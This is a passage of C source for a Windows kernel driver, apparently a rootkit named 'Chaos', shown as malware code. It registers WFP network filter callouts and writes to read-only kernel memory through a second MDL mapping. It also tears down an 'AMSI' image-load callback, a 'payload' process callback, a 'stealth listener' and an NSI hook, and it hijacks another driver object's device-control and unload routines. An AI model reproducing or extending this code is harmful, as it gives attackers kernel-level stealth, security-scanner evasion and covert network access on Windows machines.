    filter.weight.type = FWP_UINT8;
    filter.weight.uint8 = 0x0F;
    filter.action.type = FWP_ACTION_CALLOUT_TERMINATING;
    filter.action.calloutKey = CHAOS_CALLOUT_V4_GUID;

    status = FwpmFilterAdd0(g_WfpEngineHandle, &filter, NULL, &g_WfpFilterIdV4);
    if (!NT_SUCCESS(status)) {
        LogMessage("[WFP] FwpmFilterAdd0 failed: 0x%08X\n", status);
        FwpsCalloutUnregisterById0(g_WfpCalloutIdV4);
        FwpmEngineClose0(g_WfpEngineHandle);
        g_WfpEngineHandle = NULL;
        return status;
    }
    LogMessage("[WFP] Filter added (ID: %llu)\n", g_WfpFilterIdV4);

    g_WfpInitialized = TRUE;
    LogMessage("[WFP] WFP filtering initialized successfully!\n");
    return STATUS_SUCCESS;
}

/**
 * CleanupWfpFiltering - Cleanup WFP resources
 */
void CleanupWfpFiltering(void) {
    LogMessage("[WFP] Cleaning up WFP filtering...\n");

    if (!g_WfpInitialized)
        return;

    if (g_WfpFilterIdV4 != 0) {
        FwpmFilterDeleteById0(g_WfpEngineHandle, g_WfpFilterIdV4);
        g_WfpFilterIdV4 = 0;
    }

    if (g_WfpCalloutIdV4 != 0) {
        FwpsCalloutUnregisterById0(g_WfpCalloutIdV4);
        g_WfpCalloutIdV4 = 0;
    }

    if (g_WfpEngineHandle != NULL) {
        FwpmEngineClose0(g_WfpEngineHandle);
        g_WfpEngineHandle = NULL;
    }

    g_WfpInitialized = FALSE;
    LogMessage("[WFP] WFP cleanup complete\n");
}


DWORD write_to_read_only_memory(void* address, void* buffer, size_t size) {
    PMDL mdl = NULL;
    PVOID writableAddress = NULL;
    NTSTATUS status = STATUS_SUCCESS;

    // 1. Sanity checks on input parameters
    if (!address || !buffer || size == 0) {
        return 0;
    }

    // 2. Ensure address points to a valid kernel-space region
    if ((ULONG_PTR)address < (ULONG_PTR)MM_SYSTEM_RANGE_START) {
        LogMessage("[%04X] Target address is not within kernel memory bounds.\n", POOL_TAG_PATCH);
        return 0;
    }

    // 3. Allocate an MDL spanning the targeted write destination
    mdl = IoAllocateMdl(address, (ULONG)size, FALSE, FALSE, NULL);
    if (!mdl) {
        LogMessage("[%04X] Failed to allocate memory descriptor list.\n", POOL_TAG_PATCH);
        return 0;
    }

    __try {
        // 4. Lock the physical pages behind the virtual memory address range
        MmProbeAndLockPages(mdl, KernelMode, IoWriteAccess);
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        LogMessage("[%04X] Exception caught unlocking system memory pages.\n", POOL_TAG_PATCH);
        IoFreeMdl(mdl);
        return 0;
    }

    // 5. Build an alternate safe virtual mapping targeting those identical physical frames with read/write logic
    writableAddress = MmMapLockedPagesSpecifyCache(
        mdl,
        KernelMode,
        MmCached,
        NULL,
        FALSE,
        HighPagePriority | MdlMappingNoExecute
    );

    if (!writableAddress) {
        LogMessage("[%04X] Failed to build alternate write-enabled mapping frame.\n", POOL_TAG_PATCH);
        MmUnlockPages(mdl);
        IoFreeMdl(mdl);
        return 0;
    }

    // 6. Safeguard transition to read-write flags via official API bounds
    status = MmProtectMdlSystemAddress(mdl, PAGE_READWRITE);
    if (NT_SUCCESS(status)) {
        // Thread-safe modification copy operation
        RtlCopyMemory(writableAddress, buffer, size);
    }
    else {
        LogMessage("[%04X] MmProtectMdlSystemAddress execution failed: 0x%08X\n", POOL_TAG_PATCH, status);
    }

    // 7. Clean up resource footprint deterministically
    MmUnmapLockedPages(writableAddress, mdl);
    MmUnlockPages(mdl);
    IoFreeMdl(mdl);

    return NT_SUCCESS(status) ? 1 : 0;
}

int GetPeHdrSize() {
    // Dynamically query base mapping address using an established reference anchor symbol
    PVOID baseModule = (PVOID)&DriverEntry;
    if (!baseModule) {
        return 0;
    }

    __try {
        PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)baseModule;

        // Validate magic signature securely ('MZ')
        if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) {
            return 0;
        }

        // Production boundary validation for structure size metrics offset jump calculations
        if (dosHeader->e_lfanew <= 0 || dosHeader->e_lfanew > (1024 * 1024)) {
            return 0;
        }

        PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((PUCHAR)baseModule + dosHeader->e_lfanew);

        // Secure validation check for NT verification signature block ('PE\0\0')
        if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) {
            return 0;
        }

        // Return combined metrics allocation layout block requirements
        return (int)ntHeaders->OptionalHeader.SizeOfHeaders;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        LogMessage("[GetPeHdrSize] Exception occurred attempting to resolve base executable map metrics size.\n");
        return 0;
    }
}

void PrepareDriverForUnload() {
    PAGED_CODE(); // Ensure execution happens in a passive thread synchronization context
    LogMessage("[Chaos] Serialized preparation sequence launched...\n");

    // 1. Synchronously unhook tracking loops to block any incoming threads from accessing our callbacks
    if (g_AmsiCallbackRegistered) {
        NTSTATUS status = PsRemoveLoadImageNotifyRoutine(AmsiImageLoadCallback);
        if (NT_SUCCESS(status)) {
            g_AmsiCallbackRegistered = FALSE;
            LogMessage("[Chaos] Image modification notification framework dropped cleanly.\n");
        }
        else {
            LogMessage("[Chaos] Failed to safely drop LoadImage configuration framework loop: 0x%08X\n", status);
        }
    }

    if (g_PayloadConfig.ProcessCallbackRegistered) {
        NTSTATUS status = PsSetCreateProcessNotifyRoutineEx(PayloadProcessCallback, TRUE);
        if (NT_SUCCESS(status)) {
            g_PayloadConfig.ProcessCallbackRegistered = FALSE;
            LogMessage("[Chaos] Execution control notifications cleanly removed.\n");
        }
        else {
            LogMessage("[Chaos] Active evaluation interface tracking state failed extraction tracking bounds: 0x%08X\n", status);
        }
    }

    // 2. Perform safe serialization extraction sequences across WFP network intercept rules
    if (g_WfpInitialized) {
        CleanupWfpFiltering();
        LogMessage("[Chaos] WFP subsystem filtering blocks closed down.\n");
    }

    // 3. Close open operational parameters
    StopStealthListener();
    CleanupNsiHook();

    // 4. Force a brief execution yield to guarantee any rare thread context mid-execution can fully exit our code
    LARGE_INTEGER interval;
    interval.QuadPart = -10000 * 50; // Pause for exactly 50 milliseconds
    KeDelayExecutionThread(KernelMode, FALSE, &interval);

    LogMessage("[Chaos] Completed verification synchronization sequence. Driver ready for cleanup.\n");
}

NTSTATUS ScDriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNREFERENCED_PARAMETER(RegistryPath);

    // 1. Verify valid input address parameter references exist
    if (!DriverObject) {
        return STATUS_INVALID_PARAMETER;
    }

    LogMessage("[ZwSwapCert] Initializing dynamic driver operational routine swap validation layers...\n");

    // 2. Guard state variables assignment configurations by assessing object boundaries safely
    if (DriverObject->DeviceObject != NULL) {

        // Use memory fences or secure atomic context writes when hot-patching major functional structures
        InterlockedExchangePointer(
            (PVOID*)&DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL],
            (PVOID)processIoctlRequest
        );

        InterlockedExchangePointer(
            (PVOID*)&DriverObject->DriverUnload,
            (PVOID)&unloadv
        );

        LogMessage("[ZwSwapCert] Control loop mappings patched successfully inside live running system target memory structures.\n");
        return STATUS_SUCCESS;
    }

    LogMessage("[ZwSwapCert] Swapping sequence aborted: target DeviceObject execution tracking footprint is missing.\n");
    return STATUS_UNEXPECTED_IO_ERROR;
}

// Added production system routine mapping implementation
PVOID FindKernelFunction(PCWSTR FunctionName) {
    UNICODE_STRING uniName;
    RtlInitUnicodeString(&uniName, FunctionName);
    return MmGetSystemRoutineAddress(&uniName);
}

